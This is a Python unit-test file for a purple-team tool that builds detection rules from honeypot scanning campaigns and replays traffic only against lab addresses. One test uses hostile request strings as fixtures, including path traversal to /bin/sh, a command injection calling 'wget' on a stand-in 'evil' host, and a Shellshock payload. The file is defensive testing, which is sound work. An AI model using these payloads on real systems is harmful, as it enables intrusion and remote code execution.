import threading, sys, unittest
from contextlib import closing
from datetime import timedelta
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))
import purple as cli
from app import campaigns, purple
from tests.test_campaigns import START, VPN, CampaignTests as Base

AGENTS = ["PAN GlobalProtect/6.1.4-720 (Microsoft Windows 10 Pro, 64-bit)", "PAN GlobalProtect/5.2.10 (Microsoft Windows 10 Pro)", "Mozilla/5.0 Chrome/126.0"]


class PurpleTests(unittest.TestCase):
    setUpClass, tearDownClass = classmethod(Base.setUpClass.__func__), classmethod(Base.tearDownClass.__func__)
    tearDown, build = Base.tearDown, Base.build

    def setUp(self):
        Base.setUp(self); purple._cache.clear()

    def web(self, pairs, tool="T"):
        pairs = list(pairs)
        for i in range(5):
            for k, (page, agent) in enumerate(pairs):
                self.f.add(f"203.0.113.{i}", START + timedelta(minutes=i, seconds=k), path=page, ja4h=tool, agent=agent)
        return self.build()[0]["id"]

    def server(self):
        s = cli.ThreadingHTTPServer(("127.0.0.1", 0), cli.Practice)
        threading.Thread(target=s.serve_forever, daemon=True).start()
        self.addCleanup(s.server_close); self.addCleanup(s.shutdown)
        return s.server_address[1]

    def test_loop_from_seen_to_detected(self):
        cid = self.web(zip(VPN, AGENTS)); k = purple.kit(cid)
        self.assertEqual((k["status"], k["strength"], len(k["steps"])), ("seen", "strong", 3))
        self.assertIn("PagesHit >= 2", k["rules"][0]["text"])
        self.assertNotIn("203.0.113", "".join(r["text"] for r in k["rules"]))
        with self.assertRaises(ValueError): purple.mark(cid, "detected")
        sent = purple.replay(cid, f"127.0.0.1:{self.server()}", 2, 0, lambda m: None)
        self.assertEqual(sent, 6)
        log = (campaigns.archive.config.DATA_DIR / "practice_access.log").read_text()
        for page, agent in zip(VPN, AGENTS): self.assertEqual(log.count(f'{page} HTTP/1.1" 404 0 "-" "{agent}"'), 2)
        self.assertEqual(purple.kit(cid)["status"], "replayed")
        purple.mark(cid, "missed"); purple.mark(cid, "detected")
        self.assertEqual(purple.statuses(), {cid: "detected"})
        campaigns.update(rebuild=True)      # results survive a rebuild
        self.assertEqual(purple.kit(cid)["status"], "detected")

    def test_practice_check(self):
        cid = self.web(zip(VPN, AGENTS)); log = campaigns.archive.config.DATA_DIR / "practice_access.log"
        with self.assertRaises(purple.NotAllowed): purple.check(cid, log)
        line = lambda t, page, agent, ip="10.0.0.5": f'{ip} - - [23/Dec/2026:12:{t} +0000] "POST {page}?a=1 HTTP/1.1" 404 0 "-" "{agent}"\n'
        quiet = [line("01:00", VPN[0], AGENTS[0]) * 9,                                         # one page only
                 "".join(line("01:00", p, AGENTS[0]) for p in VPN),                            # one real client
                 line("01:00", VPN[0], AGENTS[0]) + line("11:00", VPN[1], AGENTS[1]),           # too far apart
                 line("01:00", VPN[0], AGENTS[0]) + line("02:00", VPN[1], AGENTS[1], "10.0.0.6"),  # two sources
                 "broken line\n"]
        for text in quiet:
            log.write_text(text); self.assertEqual(purple.check(cid, log)["alerts"], [], text)
        self.assertEqual(purple.statuses(), {})
        log.unlink(); purple.replay(cid, f"127.0.0.1:{self.server()}", 2, 0, lambda m: None)
        r = purple.check(cid, log)
        self.assertEqual((sum(a["requests"] for a in r["alerts"]), r["alerts"][0]["pages"], r["noisy"]), (6, 3, False))
        self.assertEqual(purple.statuses()[cid], "practice")
        purple.mark(cid, "missed"); purple.check(cid, log)
        self.assertEqual(purple.statuses()[cid], "missed")      # a practice pass never hides a real result

    def test_practice_check_reports_a_noisy_rule(self):
        for i in range(5): self.f.add(f"203.0.113.{i}", START, path="/x/login", ja4h="T", agent=f"random{i}")
        cid = self.build()[0]["id"]; log = campaigns.archive.config.DATA_DIR / "l"; log.write_text("")
        self.assertTrue(purple.check(cid, log)["noisy"])

    def test_one_program_name_for_all_pages_is_not_strong(self):
        self.assertEqual(purple.kit(self.web([("/.env", "a"), ("/.git/config", "a")]))["strength"], "medium")

    def test_public_targets_are_refused(self):
        cid = self.web(zip(VPN, AGENTS))
        for t in ("8.8.8.8", "http://203.0.113.50", "169.254.169.254", "0.0.0.0", "https://[2606:4700::1111]", "100.64.0.1", "[::ffff:8.8.8.8]", "ftp://127.0.0.1", "http://", "http://127.0.0.1:99999"):
            with self.assertRaises(purple.NotAllowed, msg=t): purple.replay(cid, t, 1, 0, lambda m: None)
        for t in ("127.0.0.1", "192.168.56.10", "10.1.2.3", "172.16.0.4", "::1"): self.assertEqual(purple.lab_address(t), t)
        self.assertEqual(purple.statuses(), {})

    def test_unreachable_target_changes_nothing(self):
        cid = self.web(zip(VPN, AGENTS))
        with self.assertRaises(purple.NotAllowed): purple.replay(cid, "127.0.0.1:1", 1, 0, lambda m: None)
        self.assertEqual(purple.statuses(), {})

    def test_attack_text_is_never_replayed_but_rules_stay_valid(self):
        cid = self.web([("/cgi-bin/../../bin/sh", "x"), ("/a;wget+http://evil/x", "x"), ('/b"]; Heartbeat //', "x"), ("/shell.php", "() { :; }; id")])
        k = purple.kit(cid)
        self.assertEqual(k["steps"], []); self.assertEqual(len(k["rules"]), 4)
        self.assertIn('"/b\\"]; heartbeat //"', k["rules"][0]["text"])
        with self.assertRaises(purple.NotAllowed): purple.replay(cid, "127.0.0.1", 1, 0, lambda m: None)

    def test_query_strings_are_never_kept(self):
        cid = self.web([("/login.php?cmd=evilthing", "a"), ("/admin.php?x=evilthing", "a")])
        self.assertNotIn("evilthing", repr(purple.kit(cid)))

    def test_home_page_group_has_no_rule(self):
        cid = self.web([("/", "a")]); k = purple.kit(cid)
        self.assertIsNone(k["rules"]); self.assertTrue(k["why_not"])

    def test_services(self):
        for i in range(4):
            for n, s in enumerate(("ssh", "rdp", "sip")): self.f.add(f"203.0.{n}.{i}", START, protocol=s, hassh="H" if s == "ssh" else None)
        got = {c["name"]: purple.kit(c["id"]) for c in self.build()}
        self.assertEqual({n: (k["kind"], bool(k["rules"])) for n, k in got.items()}, {"SSH logins": ("ssh", True), "RDP service": ("connect", True), "SIP service": (None, False)})

    def test_spoofable_sessions_are_left_out(self):
        self.web(zip(VPN, AGENTS))
        with closing(campaigns.connect()) as c, c: c.execute("UPDATE sessions SET spoofable=1 WHERE src_ip='203.0.113.1'"); c.execute("DELETE FROM campaign_done")
        campaigns._cache.clear(); campaigns.update()
        self.assertEqual(campaigns.overview()["campaigns"][0]["sources"], 4)


if __name__ == "__main__":
    unittest.main()
